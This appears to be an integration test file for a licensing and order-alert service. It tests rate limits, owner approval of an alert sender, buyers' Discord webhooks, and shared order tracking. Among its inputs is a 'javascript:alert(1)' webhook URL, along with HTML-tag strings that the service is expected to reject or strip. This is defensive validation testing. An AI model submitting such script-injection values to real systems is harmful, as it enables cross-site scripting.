    } finally { sqlRun("UPDATE accounts SET key_hash = NULL WHERE key_hash = 'held-for-test'"); }
  });
  await test("the link stops working after 24 hours, and asks are limited to 10 a day per license", async () => {
    const id = lsLink.match(/\/accounts\/list\/([^?]+)/)[1];
    execFileSync(process.execPath, [...wrangler, "d1", "execute", "orbit-license", "--local", "--persist-to", join(tmp, "approval"), "--command", `UPDATE account_lists SET created_at = created_at - 86400001 WHERE id = '${id}'`], { cwd: root, env, stdio: "pipe" });
    const r = await fetchOnce(lsLink), html = await r.text();
    assert.equal(r.status, 410); assert.match(html, /This link has expired\. Ask again from FAFO: Settings → Accounts to assign → See my list\./);
    assert.doesNotMatch(html, /@outlook\.com/, "and lists nothing");
    assert.equal((await send(lsLink, { action: "add", store: "target", accounts: "too.late@example.com:pw" })).status, 410, "and changes nothing");
    assert.equal((await send(lsLink, { action: "copy", pick: "target too.late@example.com" })).status, 410, "and copies nothing");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts WHERE email_norm = 'too.late@example.com'")[0].n, 0);
    let n = dbRows(`SELECT COUNT(*) AS n FROM account_lists WHERE key_hash = (SELECT key_hash FROM account_lists WHERE id = '${id}') AND created_at > ${Date.now() - 86400000}`)[0].n;
    while (n < 10) { assert.equal((await askList()).status, 200); n++; }
    const before = webhookPosts.length;
    assert.equal((await askList()).status, 429, "the 11th today");
    assert.equal(webhookPosts.length, before, "nothing posted");
    assert.equal((await askList(hanaKey)).status, 200, "another license still can");
  });
  await test("CSV batches count toward 30 an hour per license", async () => {
    let sent = 0, limited = false;
    for (let i = 0; i < 40 && !limited; i++){
      const st = (await slots("/submissions", frankKey, { csv, slots: 1 })).status;
      if (st === 429) limited = true; else { assert.equal(st, 200); sent++; }
    }
    assert.ok(limited, "hit the limit");
    const d = await (await admin("/admin/submissions")).json();
    assert.equal(d.submissions.filter((x) => x.key_last4 === frankKey.slice(-4) && Date.now() - x.created_at < 3600e3).length, 30);
  });

  console.log("\nOrder alerts (app 1.9.69+)");
  // Frank's Orbit is the owner's here; Gina and Bob were given accounts above.
  // fetchOnce retries UND_ERR_SOCKET: wrangler dev can close a connection left idle while a test reads the database, and a
  // GET can reuse it just as it closes (the request never reached the worker), which otherwise flakes master-list reads.
  const getAuth = (path, key) => fetchOnce(BASE + path, { headers: { authorization: "Bearer " + key }, cache: "no-store" });
  const putAuth = (path, key, body) => fetch(BASE + path, { method: "PUT", headers: { authorization: "Bearer " + key, "content-type": "application/json" }, body: JSON.stringify(body) });
  const reviewIn = (content) => (content.match(/\((http[^)]+\/alerts\/review\/[^)]+)\)/) || [])[1];
  const today = new Date().toISOString().slice(0, 10);
  let ginaAcct, bobAcct, firstAlert;
  const orderEvent = (o) => ({ account: ginaAcct.email.toUpperCase(), store: "target", storeName: "Target", orderNo: "ord-1001", item: "Pokémon 151 Booster Bundle", qty: "2", total: "$59.98", stage: "placed", at: today, ...o });
  await test("only the allowed sender sends order alerts or sees the accounts given out", async () => {
    const given = (await accounts()).given;
    ginaAcct = given.find((a) => a.key_last4 === ginaKey.slice(-4)); bobAcct = given.find((a) => a.key_last4 === bobKey.slice(-4));
    assert.ok(ginaAcct && bobAcct, "accounts given out above");
    assert.equal((await slots("/alerts", frankKey, { events: [orderEvent()] })).status, 403);
    assert.equal((await getAuth("/alerts/accounts", frankKey)).status, 403);
    assert.equal((await slots("/alerts", null, { events: [orderEvent()] })).status, 401);
    assert.deepEqual(await (await getAuth("/alerts/sender", frankKey)).json(), { status: "none", canAsk: true });
  });
  let senderLink;
  await test("asking posts a review link to the channel; it waits for the owner", async () => {
    assert.deepEqual(await (await slots("/alerts/sender", frankKey, { name: "Owner" })).json(), { status: "pending" });
    await new Promise((ok) => setTimeout(ok, 400));
    const m = webhookPosts.at(-1).content;
    assert.match(m, /Let this FAFO send order alerts to buyers\?/); assert.match(m, /\*\*Owner\*\* · @frank · license …/);
    senderLink = reviewIn(m); assert.ok(senderLink, m);
    assert.equal((await (await getAuth("/alerts/sender", frankKey)).json()).status, "pending");
    const reviewPage = await (await fetch(senderLink)).text();
    assert.match(reviewPage, /Only allow it if you turned it on/);
    assert.ok(reviewPage.includes("Allowing it lets this FAFO tell buyers about orders placed on the accounts you assigned them: the store, their profile, the item, the total, the status and its tracking numbers. Never the account's email or password. One FAFO sends them at a time."),
      "orders only: no Target drawings (none go to buyers since 2026-12-08)");
    assert.ok(!/drawing/i.test(reviewPage), "the Target drawings aren't named");
    assert.equal((await fetch(senderLink.replace(/t=[^&]+/, "t=wrong"))).status, 404);
  });
  await test("allowing it makes that license the sender, and the channel message says so", async () => {
    assert.match(await (await offerPost(senderLink, "allow")).text(), /Allowed\. Orders on the accounts you assign now reach the buyers who have them\./);
    await new Promise((ok) => setTimeout(ok, 300));
    assert.match(webhookEdits.at(-1).content, /Sends order alerts to buyers/);
    assert.equal((await (await getAuth("/alerts/sender", frankKey)).json()).status, "allowed");
    assert.match(await (await offerPost(senderLink, "refuse")).text(), /Sends order alerts to buyers/, "decided: stays allowed");
    const acc = (await (await getAuth("/alerts/accounts", frankKey)).json()).accounts;
    assert.ok(acc.some((a) => a.email === ginaAcct.email && a.store === "target") && acc.some((a) => a.email === bobAcct.email), "the accounts given out");
    assert.ok(acc.every((a) => Object.keys(a).sort().join() === "email,store"), "just the email and store, never passwords");
    assert.equal((await getAuth("/alerts/accounts", ginaKey)).status, 403);
  });
  await test("an order on a given-out account reaches that buyer, without the account", async () => {
    const r = await (await slots("/alerts", frankKey, { events: [
      orderEvent(), orderEvent({ account: "nobody@example.com" }), orderEvent({ store: "walmart" }), orderEvent({ at: "2020-01-01", orderNo: "OLD-1" }), orderEvent({ stage: "lost" })] })).json();
    assert.deepEqual(r, { ok: true, sent: 1, already: 0, unknown: 4 }, "not given out, another store, from before it was given out, or not a step");
    const got = await (await getAuth("/alerts", ginaKey)).json();
    assert.equal(got.alerts.length, 1);
    firstAlert = got.alerts[0];
    const { id, oid, createdAt, ...rest } = firstAlert;
    assert.deepEqual(rest, { store: "target", storeName: "Target", profile: ginaAcct.profile, orderNo: "ORD-1001", item: "Pokémon 151 Booster Bundle", qty: "2", total: "$59.98", stage: "placed", at: today });
    assert.ok(id && oid && createdAt > 0);
    assert.doesNotMatch(JSON.stringify(got), new RegExp(ginaAcct.email.replace(/[.+]/g, "\\$&"), "i"), "never the account");
    assert.equal((await (await getAuth("/alerts", bobKey)).json()).alerts.length, 0, "nothing for anyone else");
    assert.equal((await getAuth("/alerts", null)).status, 401);
  });
  await test("after a reassign, an order on the new account reaches the buyer, and none on the old one", async () => {
    const old = new Date(Date.now() - 3 * 86400000).toISOString().slice(0, 10);
    const r = await (await slots("/alerts", frankKey, { events: [orderEvent({ account: rosaNew, orderNo: "re-1" }), orderEvent({ account: rosaOld, orderNo: "re-2" }),
      orderEvent({ account: rosaNew, store: "pokemoncenter", storeName: "Pokémon Center", orderNo: "re-3" }), orderEvent({ account: rosaNew, orderNo: "re-4", at: old })] })).json();
    assert.deepEqual(r, { ok: true, sent: 2, already: 0, unknown: 2 }, "the old one is no one's now, and an order from before it was given to them was someone else's");
    const got = await (await getAuth("/alerts", rosaKey)).json();
    assert.deepEqual(got.alerts.map((x) => [x.orderNo, x.store, x.profile]).sort(), [["RE-1", "target", "Rosa A"], ["RE-3", "pokemoncenter", "Rosa A"]]);
    const accts = (await (await getAuth("/alerts/accounts", frankKey)).json()).accounts;
    assert.ok(accts.some((x) => x.email === rosaNew && x.store === "target") && accts.some((x) => x.email === rosaNew && x.store === "pokemoncenter"), "the sender's FAFO looks for orders on the new one");
    assert.ok(!accts.some((x) => x.email.toLowerCase() === rosaOld.toLowerCase()), "and not on the old one");
  });
  await test("the same step isn't sent twice; the next one is, under the same order", async () => {
    assert.deepEqual(await (await slots("/alerts", frankKey, { events: [orderEvent()] })).json(), { ok: true, sent: 0, already: 1, unknown: 0 });
    assert.deepEqual(await (await slots("/alerts", frankKey, { events: [orderEvent({ stage: "shipped" })] })).json(), { ok: true, sent: 1, already: 0, unknown: 0 });
    const since = await (await getAuth("/alerts?since=" + firstAlert.createdAt, ginaKey)).json();
    assert.deepEqual(since.alerts.map((a) => [a.stage, a.oid]), [["shipped", firstAlert.oid]]);
    assert.equal((await slots("/alerts", frankKey, { events: [] })).status, 400);
    assert.equal((await slots("/alerts", frankKey, { events: Array.from({ length: 201 }, () => orderEvent()) })).status, 400);
  });
  await test("a buyer's own Discord webhook is checked with a test post, then gets their alerts", async () => {
    const hook = `http://127.0.0.1:${DISCORD_PORT}/buyerhook/123456789/tok_gina_abcdefghijklmnopqrstuvwxyz`;
    assert.deepEqual(await (await getAuth("/alerts/webhook", ginaKey)).json(), { set: false });
    for (const url of ["https://example.com/hook", "https://discord.com/api/webhooks/abc/def", "javascript:alert(1)"])
      assert.equal((await putAuth("/alerts/webhook", ginaKey, { url })).status, 400, url);
    const dead = await putAuth("/alerts/webhook", ginaKey, { url: hook.replace("/buyerhook/", "/buyerhook/dead/") });
    assert.equal(dead.status, 400); assert.match((await dead.json()).error, /Discord answered 404\. Check the webhook link\./);
    assert.deepEqual(await (await putAuth("/alerts/webhook", ginaKey, { url: hook })).json(), { set: true });
    assert.equal(buyerHookPosts.at(-1).content, "✅ FAFO will post your order alerts here.");
    assert.equal((await (await getAuth("/alerts/webhook", ginaKey)).json()).set, true);
    const before = buyerHookPosts.length;
    await slots("/alerts", frankKey, { events: [orderEvent({ stage: "delivered" }), orderEvent({ account: bobAcct.email, orderNo: "BOB-7" })] });
    await new Promise((ok) => setTimeout(ok, 500));
    const posted = buyerHookPosts.slice(before);
    assert.equal(posted.length, 1, "Gina's alert only: Bob has no webhook");
    assert.equal(posted[0].content, `🏠 **Delivered** · Target\n${ginaAcct.profile} · Pokémon 151 Booster Bundle ×2 · $59.98\n-# Order #ORD-1001 · ${today}`);
    assert.deepEqual(posted[0].allowed_mentions, { parse: [] });
    assert.equal((await (await getAuth("/alerts", bobKey)).json()).alerts[0].orderNo, "BOB-7");
  });
  await test("removing the webhook stops the posts; setting one again right away waits a moment", async () => {
    const hook = `http://127.0.0.1:${DISCORD_PORT}/buyerhook/123456789/tok_gina_abcdefghijklmnopqrstuvwxyz`;
    assert.equal((await putAuth("/alerts/webhook", ginaKey, { url: hook })).status, 429, "one change every 5 seconds");
    assert.deepEqual(await (await putAuth("/alerts/webhook", ginaKey, { url: "" })).json(), { set: false });
    const before = buyerHookPosts.length;
    await slots("/alerts", frankKey, { events: [orderEvent({ orderNo: "ORD-2002" })] });
    await new Promise((ok) => setTimeout(ok, 400));
    assert.equal(buyerHookPosts.length, before);
    assert.equal((await (await getAuth("/alerts", ginaKey)).json()).alerts.length, 4, "still kept for the app");
  });
  await test("allowing another license replaces the sender; refusing one leaves it out", async () => {
    await slots("/alerts/sender", bobKey, { name: "Second PC" });
    await new Promise((ok) => setTimeout(ok, 400));
    await offerPost(reviewIn(webhookPosts.at(-1).content), "allow");
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal((await slots("/alerts", frankKey, { events: [orderEvent({ orderNo: "ORD-3003" })] })).status, 403, "the first one no longer sends");
    assert.equal((await (await getAuth("/alerts/sender", frankKey)).json()).status, "none");
    assert.ok(webhookEdits.some((e) => /No longer sends order alerts/.test(e.content)), "its channel message says so");
    await slots("/alerts/sender", ginaKey, {});
    await new Promise((ok) => setTimeout(ok, 400));
    assert.match(await (await offerPost(reviewIn(webhookPosts.at(-1).content), "refuse")).text(), /Refused\. This FAFO won&#39;t send order alerts\./);
    assert.equal((await (await getAuth("/alerts/sender", ginaKey)).json()).status, "refused");
    assert.equal((await slots("/alerts", ginaKey, { events: [orderEvent()] })).status, 403);
    assert.equal((await (await getAuth("/alerts/sender", bobKey)).json()).status, "allowed");
  });
  await test("admin lists who sends alerts and how many each buyer got, never what they say", async () => {
    const d = await (await admin("/admin/alerts")).json();
    assert.deepEqual(d.senders.map((s) => s.status).sort(), ["allowed", "refused", "replaced"]);
    const g = d.buyers.find((b) => b.username === "gina");
    assert.equal(g.alerts, 4); assert.equal(g.discordWebhook, false);
    assert.doesNotMatch(JSON.stringify(d), /ORD-1001|Booster|review_token/);
  });

  console.log("\nOrders the owner sends a buyer (app 1.9.138)");
  // Bob's FAFO sends order alerts now (above). Gina and Rosa are buyers, and GH_KEY is a key made by hand that sent slots.
  const idOf = async (k) => (await hashOfKey(k.toUpperCase())).slice(0, 16);
  const shareEvent = (o) => ({ store: "target", storeName: "Target", orderNo: "sh-1", item: "Ditto Premium Collection", qty: "2", total: "$119.98", stage: "placed", at: today,
    shipTo: "Sam Buyer", shipAddr: "1 Main St, Apt 2, Austin, TX 78701", tracking: [{ number: "1ZWY0000000000001", carrier: "ups" }], ...o });
  const share = (to, events, key = bobKey) => slots("/alerts/share", key, { to, events });
  const alertsOf = async (key, since = 0) => (await (await getAuth("/alerts?since=" + since, key)).json()).alerts;
  let ginaId, rosaId;
  await test("only the sender lists its buyers: every license not turned off and keys made by hand that sent slots, never a key", async () => {
    ginaId = await idOf(ginaKey); rosaId = await idOf(rosaKey);
    assert.equal((await getAuth("/alerts/buyers", ginaKey)).status, 403);
    assert.equal((await getAuth("/alerts/buyers", "PVLT-NOPE-NOPE-NOPE-NOPE")).status, 401);
    const r = await (await getAuth("/alerts/buyers", bobKey)).json();
    const gina = r.buyers.find((b) => b.id === ginaId), gh = r.buyers.find((b) => b.id === ghHash.slice(0, 16));
    assert.deepEqual([gina.user, gina.last4], ["gina", ginaKey.slice(-4)]);
    assert.ok(gh && gh.user === "" && gh.last4 === GH_KEY.slice(-4), "a key made by hand that sent slots");
    const bobId = await idOf(bobKey);
    assert.ok(!r.buyers.some((b) => b.id === bobId), "not its own FAFO");
    assert.ok(r.buyers.some((b) => b.id === rosaId));
    assert.ok(r.buyers.every((b) => Object.keys(b).sort().join() === "at,id,last4,name,user" && /^[0-9a-f]{16}$/.test(b.id)));
    const text = JSON.stringify(r);
    for (const k of [ginaKey, rosaKey, GH_KEY]) assert.ok(!text.includes(k.replace(/-/g, "").slice(4, 12)) && !text.includes(k), "never a key");
    assert.ok(!text.includes(ghHash), "never a whole hash");
  });
  await test("an order the owner sends reaches that buyer with its ship-to and tracking, whatever account it was on, and isn't billed", async () => {
    const before = await alertsOf(ginaKey), last = Math.max(...before.map((a) => a.createdAt));
    const r = await (await share(ginaId, [shareEvent(), shareEvent({ orderNo: "ORD-1001", tracking: [] }), shareEvent({ stage: "lost", orderNo: "x" })])).json();
    assert.deepEqual(r, { ok: true, sent: 1, already: 1, updated: 1, bad: 1, other: 0, res: ["sent", "updated", "bad"] }, "ORD-1001's step reached Gina already (an account given to her): its details come as an update");
    const got = await alertsOf(ginaKey, last);
    const sh = got.find((a) => a.orderNo === "SH-1"), up = got.find((a) => a.orderNo === "ORD-1001");
    const { id, oid, createdAt, ...rest } = sh;
    assert.deepEqual(rest, { store: "target", storeName: "Target", profile: "", orderNo: "SH-1", item: "Ditto Premium Collection", qty: "2", total: "$119.98", stage: "placed", at: today,
      shipTo: "Sam Buyer", shipAddr: "1 Main St, Apt 2, Austin, TX 78701", tracking: [{ number: "1ZWY0000000000001", carrier: "ups" }], dates: {} });
    assert.equal(up.stage, "update"); assert.equal(up.oid, firstAlert.oid, "the same order as the alert for her account");
    assert.deepEqual([up.shipTo, up.tracking], ["Sam Buyer", []]);
    const all = await alertsOf(ginaKey);
    assert.ok(all.filter((a) => a.orderNo === "ORD-1001" && a.stage !== "update").every((a) => a.shipTo === "Sam Buyer"), "its steps have the details too");
    assert.ok(before.filter((a) => a.orderNo === "BOB-7").length === 0 && (await alertsOf(bobKey)).every((a) => a.orderNo !== "SH-1"), "nobody else's");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM billing_lines")[0].n, 0, "never billed");
  });
  await test("Add to their invoice (1.9.161) with payments off: the order goes, its bill answers off, and no invoice gets it", async () => {
    const r = await (await share(ginaId, [shareEvent({ orderNo: "SH-OFF-1", bill: true, sub: "$99.98" }), shareEvent({ orderNo: "SH-OFF-2" })])).json();
    assert.deepEqual(r, { ok: true, sent: 2, already: 0, updated: 0, bad: 0, other: 0, res: ["sent", "sent"], bill: ["off", null] }, "one answer per event, null for one sent without bill");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM billing_lines")[0].n, 0, "never billed");
  });
  await test("a step not sent yet goes; one sent goes again only as an update when its details changed", async () => {
    const t0 = Math.max(...(await alertsOf(ginaKey)).map((a) => a.createdAt));
    assert.deepEqual(await (await share(ginaId, [shareEvent()])).json(), { ok: true, sent: 0, already: 1, updated: 0, bad: 0, other: 0, res: ["already"] }, "nothing changed");
    assert.deepEqual(await (await share(ginaId, [shareEvent({ stage: "shipped" })])).json(), { ok: true, sent: 1, already: 0, updated: 0, bad: 0, other: 0, res: ["sent"] });
    const t1 = Math.max(...(await alertsOf(ginaKey)).map((a) => a.createdAt));
    const two = [{ number: "1ZWY0000000000001", carrier: "ups" }, { number: "9400100000000000000002", carrier: "usps" }];
    assert.deepEqual(await (await share(ginaId, [shareEvent({ stage: "shipped", tracking: two })])).json(), { ok: true, sent: 0, already: 1, updated: 1, bad: 0, other: 0, res: ["updated"] });
    const got = await alertsOf(ginaKey, t1);
    assert.deepEqual(got.map((a) => [a.orderNo, a.stage]), [["SH-1", "update"]]);
    assert.deepEqual(got[0].tracking, two);
    assert.ok(t1 > t0);
    await new Promise((ok) => setTimeout(ok, 5));
    await share(ginaId, [shareEvent({ stage: "shipped", tracking: two, shipAddr: "1 Main Street, Apt 2, Austin, TX 78701" })]);
    const again = await alertsOf(ginaKey, got[0].createdAt);
    assert.deepEqual(again.map((a) => [a.orderNo, a.stage, a.shipAddr]), [["SH-1", "update", "1 Main Street, Apt 2, Austin, TX 78701"]], "one update row per order, moved on");
    assert.notEqual(again[0].id, got[0].id);
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM alerts WHERE order_no = 'SH-1' AND stage = 'update'")[0].n, 1);
  });
  await test("tracking is cleaned: numbers only, known carriers, five at most; long text is cut", async () => {
    const junk = [{ number: "1Z 999", carrier: "UPS" }, { number: "<b>x</b>", carrier: "ups" }, { number: "TBA1234567890", carrier: "spaceship" }, { number: "TBA1234567890", carrier: "amazon" },
      ...Array.from({ length: 6 }, (_, i) => ({ number: "N0000" + i, carrier: "fedex" }))];
    await share(ginaId, [shareEvent({ orderNo: "SH-2", tracking: junk, shipTo: "x".repeat(200), shipAddr: "y ".repeat(200) })]);
    const a = (await alertsOf(ginaKey)).find((x) => x.orderNo === "SH-2");
    assert.deepEqual(a.tracking, [{ number: "1Z999", carrier: "ups" }, { number: "TBA1234567890", carrier: "other" }, { number: "N00000", carrier: "fedex" }, { number: "N00001", carrier: "fedex" },
      { number: "N00002", carrier: "fedex" }], "the first five that are numbers, once each");
    assert.equal(a.shipTo.length, 80); assert.ok(a.shipAddr.length <= 160);
  });
  await test("a key made by hand gets them too; a buyer turned off, an unknown id or the owner's own FAFO doesn't", async () => {
    assert.deepEqual(await (await share(ghHash.slice(0, 16), [shareEvent({ orderNo: "GH-1" })])).json(), { ok: true, sent: 1, already: 0, updated: 0, bad: 0, other: 0, res: ["sent"] });
    assert.ok((await alertsOf(GH_KEY)).some((a) => a.orderNo === "GH-1" && a.shipTo === "Sam Buyer"));
    await admin("/admin/revoke", { key: rosaKey });
    assert.ok(!(await (await getAuth("/alerts/buyers", bobKey)).json()).buyers.some((b) => b.id === rosaId), "a license turned off isn't listed");
    const off = await share(rosaId, [shareEvent()]);
    assert.equal(off.status, 410); assert.match((await off.json()).error, /turned off/);
    await admin("/admin/restore", { key: rosaKey });
    assert.equal((await share("0123456789abcdef", [shareEvent()])).status, 404);
    assert.equal((await share("not-an-id", [shareEvent()])).status, 400);
    assert.equal((await share(await idOf(bobKey), [shareEvent()])).status, 400, "its own FAFO");
    assert.equal((await share(ginaId, [shareEvent()], ginaKey)).status, 403, "only the sender");
    assert.equal((await share(ginaId, [])).status, 400);
    assert.equal((await share(ginaId, Array.from({ length: 201 }, () => shareEvent()))).status, 400);
  });
  await test("when each step happened goes with it, kept as first sent; a date in the future or nonsense is left out", async () => {
    const d = { placed: "2026-11-02", shipped: "2026-11-03T10:00:00.000Z", delivered: "2099-01-01", canceled: "soon", arriving: "<b>" };
    await share(ginaId, [shareEvent({ orderNo: "SH-D", stage: "shipped", dates: d })]);
    const got = (await alertsOf(ginaKey)).filter((a) => a.orderNo === "SH-D");
    assert.ok(got.length && got.every((a) => JSON.stringify(a.dates) === JSON.stringify({ placed: "2026-11-02", shipped: "2026-11-03T10:00:00.000Z" })), JSON.stringify(got));
    await share(ginaId, [shareEvent({ orderNo: "SH-D", stage: "delivered", dates: { placed: "2026-11-01", shipped: "2026-11-04", delivered: "2026-11-05" } })]);
    const after = (await alertsOf(ginaKey)).filter((a) => a.orderNo === "SH-D");
    assert.deepEqual(after.find((a) => a.stage === "delivered").dates, { placed: "2026-11-02", shipped: "2026-11-03T10:00:00.000Z", delivered: "2026-11-05" }, "the first-sent dates stay, a new step's is added");
  });
  await test("an order on an account given to another buyer: a remembered address doesn't send it there, the owner picking that buyer does", async () => {
    const r = await (await share(ginaId, [shareEvent({ orderNo: "SH-R", account: rosaNew.toUpperCase(), auto: true }), shareEvent({ orderNo: "SH-S", account: rosaNew, auto: false })])).json();
    assert.deepEqual([r.sent, r.other, r.res], [1, 1, ["other", "sent"]]);
    const got = await alertsOf(ginaKey);
    assert.ok(!got.some((a) => a.orderNo === "SH-R") && got.some((a) => a.orderNo === "SH-S" && a.profile === ""), "never Rosa's slot's profile on Gina's order");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM alert_details WHERE order_no = 'SH-R'")[0].n, 0, "nothing kept for it");
    const old = new Date(Date.now() - 3 * 86400000).toISOString().slice(0, 10);
    const r2 = await (await share(ginaId, [shareEvent({ orderNo: "SH-O", account: bobAcct.email, auto: true }), shareEvent({ orderNo: "SH-U", account: rosaNew, auto: true, at: old })])).json();
    assert.deepEqual(r2.res, ["sent", "sent"], "an account of the owner's own slots, or one given out after the order, doesn't stop it");
    assert.ok((await alertsOf(ginaKey)).filter((a) => ["SH-O", "SH-U"].includes(a.orderNo)).every((a) => a.profile === ""), "nor gives its profile");
  });
  await test("an order on an account given to that buyer gets its slot's profile, also when the owner sent it before its alert came", async () => {
    const first = await (await share(ginaId, [shareEvent({ orderNo: "SH-P", account: ginaAcct.email, auto: true })])).json();
    assert.deepEqual(first.res, ["sent"]);
    assert.equal((await alertsOf(ginaKey)).find((a) => a.orderNo === "SH-P").profile, ginaAcct.profile);
    await share(ginaId, [shareEvent({ orderNo: "SH-Q" })]);   // no account: sent before its alert
    const t = Math.max(...(await alertsOf(ginaKey)).map((a) => a.createdAt));
    assert.equal((await alertsOf(ginaKey)).find((a) => a.orderNo === "SH-Q").profile, "");
    const r = await (await slots("/alerts", bobKey, { events: [orderEvent({ orderNo: "sh-q" })] })).json();
    assert.deepEqual([r.sent, r.already], [0, 1], "the step was there");
    const later = (await alertsOf(ginaKey, t)).filter((a) => a.orderNo === "SH-Q");
    assert.deepEqual(later.map((a) => [a.stage, a.profile]), [["update", ginaAcct.profile]], "the update row brings the profile");
    assert.ok((await alertsOf(ginaKey)).filter((a) => a.orderNo === "SH-Q").every((a) => a.profile === ginaAcct.profile), "on its step too");
    const again = await (await slots("/alerts", bobKey, { events: [orderEvent({ orderNo: "sh-q" })] })).json();
    assert.equal(again.already, 1);
    assert.equal((await alertsOf(ginaKey, t)).filter((a) => a.orderNo === "SH-Q").length, 1, "only once");
  });
  await test("the account an order was placed on goes with it (1.9.139), and comes to an order sent before as an update", async () => {
    await share(ginaId, [shareEvent({ orderNo: "SH-A", account: "Acct.Seven@Example.com" })]);
    const rows = (await alertsOf(ginaKey)).filter((a) => a.orderNo === "SH-A");
    assert.ok(rows.length && rows.every((a) => a.account === "acct.seven@example.com"), JSON.stringify(rows));
    const t = Math.max(...(await alertsOf(ginaKey)).map((a) => a.createdAt));
    const r = await (await share(ginaId, [shareEvent({ account: "acct.eight@example.com" })])).json();   // SH-1, sent before with no account
    assert.deepStrictEqual(r.res, ["updated"]);
    const later = (await alertsOf(ginaKey, t)).filter((a) => a.orderNo === "SH-1");
    assert.deepStrictEqual(later.map((a) => [a.stage, a.account]), [["update", "acct.eight@example.com"]]);
    assert.deepStrictEqual((await (await share(ginaId, [shareEvent({ account: "acct.eight@example.com" })])).json()).res, ["already"], "the same again: nothing");
    assert.ok(!(await alertsOf(ginaKey)).some((a) => a.orderNo === "ORD-1001" && a.account), "an alert for an account given to them never names it on its own");
    await share(ginaId, [shareEvent({ orderNo: "ORD-1001", account: ginaAcct.email })]);
    assert.ok((await alertsOf(ginaKey)).filter((a) => a.orderNo === "ORD-1001").every((a) => a.account === ginaAcct.email.toLowerCase()),
      "once the owner sends that order to them, it does (the owner lets the buyers they send orders to see the accounts; its forwarded emails name it anyway)");
    sqlRun("UPDATE alert_accounts SET updated_at = 1 WHERE order_no = 'SH-A'");
    await share(ginaId, [shareEvent({ orderNo: "SH-A", account: "acct.seven@example.com" })]);
    assert.ok(dbRows("SELECT updated_at FROM alert_accounts WHERE order_no = 'SH-A'")[0].updated_at > 1, "kept from the order's last send, as its details");
  });
  await test("the store's emails forwarded to a buyer are claimed first, so two computers send each once (1.9.139)", async () => {
    const ids = ["a".repeat(24), "b".repeat(24), "c".repeat(24)], D = "k2x9q1";
    const claim = async (body, key = bobKey) => { const r = await slots("/alerts/forward/claim", key, body); return { status: r.status, body: await r.json() }; };
    const done = async (body) => (await slots("/alerts/forward/done", bobKey, body)).status;
    const one = await claim({ to: ginaId, dest: D, ids });
    assert.strictEqual(one.status, 200);
    assert.deepStrictEqual([one.body.claimed.sort(), one.body.done, one.body.busy], [ids, [], []]);
    const two = await claim({ to: ginaId, dest: D, ids });
    assert.deepStrictEqual([two.body.claimed, two.body.busy.sort()], [[], ids], "the other computer finds them taken");
    assert.strictEqual(await done({ to: ginaId, dest: D, claim: two.body.claim, sent: [ids[0]], released: [ids[1]] }), 200);
    assert.strictEqual(dbRows(`SELECT COUNT(*) AS n FROM forward_claims WHERE sent_at IS NOT NULL`)[0].n, 0, "another run's claim isn't its to mark");
    assert.strictEqual(await done({ to: ginaId, dest: D, claim: one.body.claim, sent: [ids[0]], released: [ids[1]] }), 200);
    const three = await claim({ to: ginaId, dest: D, ids });
    assert.deepStrictEqual([three.body.done, three.body.claimed, three.body.busy], [[ids[0]], [ids[1]], [ids[2]]], "sent once, released goes again, the rest still taken");
    sqlRun(`UPDATE forward_claims SET claimed_at = claimed_at - ${16 * 60000} WHERE msg_id = '${ids[2]}'`);
    assert.deepStrictEqual((await claim({ to: ginaId, dest: D, ids: [ids[2]] })).body.claimed, [ids[2]], "a claim left over 15 minutes can be taken again");
    assert.deepStrictEqual((await claim({ to: rosaId, dest: D, ids: [ids[0]] })).body.claimed, [ids[0]], "each buyer apart");
    assert.deepStrictEqual((await claim({ to: ginaId, dest: "k2x9q2", ids: [ids[0]] })).body.claimed, [ids[0]], "an address corrected after a typo gets them again");
    const hundred = Array.from({ length: 100 }, (_, i) => (i + 1).toString(16).padStart(24, "0"));
    const big = await claim({ to: ginaId, dest: D, ids: hundred });
    assert.deepStrictEqual([big.status, big.body.claimed.length], [200, 100], "100 at once");
    assert.strictEqual((await claim({ to: ginaId, dest: D, ids }, ginaKey)).status, 403, "the sender only");
    for (const bad of [{ to: ginaId, dest: D, ids: [] }, { to: ginaId, dest: D, ids: ["nothex"] }, { to: ginaId, dest: D, ids: Array.from({ length: 101 }, (_, i) => i.toString(16).padStart(24, "0")) }, { to: "x", dest: D, ids }, { to: ginaId, ids }, { to: ginaId, dest: "Not-A-Hash!", ids }])
      assert.strictEqual((await claim(bad)).status, 400, JSON.stringify(bad).slice(0, 60));
    assert.strictEqual((await claim({ to: await idOf(bobKey), dest: D, ids })).status, 400, "its own FAFO");
    assert.strictEqual(await done({ to: ginaId, dest: D, claim: "x", sent: ids }), 400);
    assert.ok(!dbRows("SELECT * FROM forward_claims").some((r) => Object.values(r).some((v) => /@/.test(String(v)))), "only hashes are kept");
  });
  await test("a buyer's own Discord webhook gets the steps sent, never the updates or the address", async () => {
    const hook = `http://127.0.0.1:${DISCORD_PORT}/buyerhook/123456789/tok_rosa_abcdefghijklmnopqrstuvwxyz`;
    assert.deepEqual(await (await putAuth("/alerts/webhook", rosaKey, { url: hook })).json(), { set: true });
    const before = buyerHookPosts.length;
    await share(rosaId, [shareEvent({ orderNo: "RS-1" })]);
    await share(rosaId, [shareEvent({ orderNo: "RS-1", tracking: [] })]);
    await new Promise((ok) => setTimeout(ok, 500));
    const posted = buyerHookPosts.slice(before);
    assert.equal(posted.length, 1, "the step only");
    assert.equal(posted[0].content, `✅ **Order placed** · Target\nDitto Premium Collection ×2 · $119.98\n-# Order #RS-1 · ${today}`);
    assert.deepEqual((await alertsOf(rosaKey)).filter((a) => a.orderNo === "RS-1").map((a) => a.stage), ["placed", "update"]);
  });

  console.log("\nTracking numbers on order alerts (page 1.9.164, 2026-12-07)");
  // The owner: "Add feature to where all Buyer's can see tracking number if they got a checkout or if I send it to them". Bob's
  // FAFO sends order alerts (above); Rosa has an account given to her (rosaNew) and her own Discord webhook (the test above).
  const trkPost = async (events) => { const r = await slots("/alerts", bobKey, { events }); assert.equal(r.status, 200); return r.json(); };
  const T1 = [{ number: "1ZTRK0000000000001", carrier: "ups" }, { number: "TBA0000000001", carrier: "other" }];
  const T2 = [...T1, { number: "9400100000000000000001", carrier: "usps" }];
  const trkSteps = (no) => dbRows(`SELECT stage FROM alerts WHERE order_no = '${no}' AND stage <> 'update' ORDER BY created_at`).map((x) => x.stage);
